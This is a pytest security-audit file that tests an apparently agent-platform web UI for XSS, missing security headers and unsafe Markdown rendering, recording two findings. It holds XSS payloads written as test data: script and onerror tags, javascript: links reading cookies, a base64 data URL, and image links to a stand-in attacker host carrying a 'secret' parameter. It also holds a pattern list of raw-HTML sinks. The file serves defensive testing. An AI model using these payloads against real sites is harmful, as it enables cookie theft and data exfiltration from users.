"""5.7a area 9: web UI: XSS via untrusted content, security headers (CSP, clickjacking), the Markdown renderer.

MOCK for the server parts. The Markdown renderer is rendered for real with Node + react-dom/server from ui/node_modules
(skipped when Node or the UI dependencies are not installed)."""

from __future__ import annotations

import json
import re
import shutil
import subprocess
from pathlib import Path

import pytest
from httpx import ASGITransport, AsyncClient

from .conftest import LEGACY, finding

ROOT = Path(__file__).resolve().parents[3]
UI = ROOT / "ui"


def _client(app, **h):
    return AsyncClient(transport=ASGITransport(app=app, raise_app_exceptions=False), base_url="http://localhost",
                       headers={"Host": "localhost", **h})


@pytest.fixture
def ui_app(project, tmp_path, monkeypatch):
    dist = tmp_path / "dist"
    dist.mkdir()
    (dist / "index.html").write_text("<!doctype html><title>AgentOS</title><div id=root></div>", encoding="utf-8")
    monkeypatch.setenv("AGENTOS_UI_DIST", str(dist))
    from agentos_server.app import create_app

    return create_app(str(project))


@pytest.mark.asyncio
@finding("F09", "no Content-Security-Policy / frame-ancestors / X-Frame-Options / nosniff on the UI or API: the "
                "UI can be framed (clickjacking of approve buttons) and there is no CSP backstop for XSS")
async def test_w1_security_headers_present(ui_app):
    async with _client(ui_app) as c:
        page = await c.get("/")
        api = await c.get("/api/v2/flows", headers={"Authorization": f"Bearer {LEGACY}"})
    for r in (page, api):
        h = {k.lower(): v for k, v in r.headers.items()}
        csp = h.get("content-security-policy", "")
        assert "frame-ancestors 'none'" in csp or h.get("x-frame-options", "").upper() == "DENY", r.url
        assert h.get("x-content-type-options") == "nosniff", r.url
    assert "script-src" in {k.lower(): v for k, v in page.headers.items()}.get("content-security-policy", "")


def test_w2_no_raw_html_sinks_in_ui_source():
    """Flow names, node configs, run outputs, KB text and pack READMEs are rendered by React (escaped). Any raw HTML
    sink in the UI source would be an XSS path for that untrusted content."""
    hits = []
    for f in (UI / "src").rglob("*.ts*"):
        text = f.read_text(encoding="utf-8", errors="replace")
        for pat in (r"dangerouslySetInnerHTML", r"\.innerHTML\s*=", r"\.outerHTML\s*=", r"insertAdjacentHTML",
                    r"\beval\(", r"new Function\(", r"rehype-raw", r"document\.write"):
            if re.search(pat, text):
                hits.append((f.relative_to(ROOT).as_posix(), pat))
    assert hits == [], hits


@pytest.mark.asyncio
async def test_w3_untrusted_values_come_back_as_json_not_html(ui_app):
    xss = "<img src=x onerror=alert(1)><script>alert(2)</script>"
    async with _client(ui_app, Authorization=f"Bearer {LEGACY}") as c:
        flow = {"id": "xss_flow", "name": xss, "entrypoint": "t",
                "nodes": {"t": {"id": "t", "type": "manual_trigger", "config": {}}}, "edges": []}
        r = await c.post("/api/v2/flows", json=flow)
        assert r.status_code in (200, 201, 422), r.text
        for resp in (await c.get("/api/v2/flows"), await c.get("/api/v2/flows/%3Cscript%3Ealert(1)%3C%2Fscript%3E"),
                     await c.get("/api/v2/flows/xss_flow")):
            assert resp.headers.get("content-type", "").startswith("application/json"), resp.headers


HARNESS = r"""
import fs from 'node:fs';
import { createRequire } from 'node:module';
import { pathToFileURL } from 'node:url';
const UI = process.argv[2], OUT = process.argv[3];
const require = createRequire(UI + '/package.json');
const ts = require('typescript');
const React = require('react');
const { renderToStaticMarkup } = require('react-dom/server');
const src = fs.readFileSync(UI + '/src/components/SafeMarkdown.tsx', 'utf8');
let js = ts.transpileModule(src, { compilerOptions: { jsx: ts.JsxEmit.ReactJSX, module: ts.ModuleKind.ESNext,
  target: ts.ScriptTarget.ES2020 } }).outputText;
const rm = pathToFileURL(UI + '/node_modules/react-markdown/index.js').href;
const jr = pathToFileURL(require.resolve('react/jsx-runtime')).href;
js = js.replace(/from ['"]react-markdown['"]/, `from '${rm}'`).replace(/from ['"]react\/jsx-runtime['"]/, `from '${jr}'`);
fs.writeFileSync(OUT + '/SafeMarkdown.mjs', js);
const mod = await import(pathToFileURL(OUT + '/SafeMarkdown.mjs').href);
const cases = JSON.parse(fs.readFileSync(OUT + '/cases.json', 'utf8'));
const out = {};
for (const [k, md] of Object.entries(cases)) out[k] = renderToStaticMarkup(React.createElement(mod.default, { content: md }));
console.log(JSON.stringify(out));
"""


def _render(tmp_path, cases: dict[str, str]) -> dict[str, str]:
    node = shutil.which("node")
    if node is None or not (UI / "node_modules" / "react-markdown").exists() or \
            not (UI / "node_modules" / "typescript").exists():
        pytest.skip("Node or the UI dependencies are not installed (npm ci in ui/)")
    (tmp_path / "h.mjs").write_text(HARNESS, encoding="utf-8")
    (tmp_path / "cases.json").write_text(json.dumps(cases), encoding="utf-8")
    p = subprocess.run([node, str(tmp_path / "h.mjs"), str(UI), str(tmp_path)], capture_output=True, text=True,
                       timeout=60)
    assert p.returncode == 0, p.stderr[-2000:]
    return json.loads(p.stdout.strip().splitlines()[-1])


def test_w4_markdown_raw_html_and_script_urls_neutralised(tmp_path):
    out = _render(tmp_path, {
        "raw": "<img src=x onerror=alert(1)><script>alert(2)</script>",
        "js_link": "[click](javascript:alert(document.cookie))",
        "js_link_enc": "[click](jav&#x09;ascript:alert(1))",
        "vbs": "[x](vbscript:msgbox(1))",
        "data_html": "[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)",
    })
    joined = " ".join(out.values()).lower()
    # raw HTML must come out escaped (&lt;...), never as a live tag or attribute
    assert not re.search(r"<script\b", joined) and not re.search(r"<[a-z]+[^>]*\sonerror=", joined), out
    assert 'href="javascript:' not in joined and 'href="vbscript:' not in joined, out
    assert 'href="data:text/html' not in joined, out


@finding("F10", "SafeMarkdown's remote-image filter is case-sensitive and misses '/\\host' (browser-normalised to "
                "//host): an untrusted document can make the viewer's browser fetch an attacker URL (tracking / "
                "exfiltration). Latent: the component is not mounted by any page in this build")
def test_w5_markdown_remote_images_blocked(tmp_path):
    out = _render(tmp_path, {
        "upper": "![a](HTTPS://evil.example/t.png?d=secret)",
        "mixed": "![a](Http://evil.example/t.png)",
        "backslash": "![a](/\\evil.example/t.png)",
        "proto_rel": "![a](//evil.example/t.png)",
        "plain": "![a](https://evil.example/t.png)",
    })
    for k, html in out.items():
        assert "evil.example" not in re.sub(r"\[Remote image blocked[^\]]*\]", "", html) or "<img" not in html, \
            (k, html)
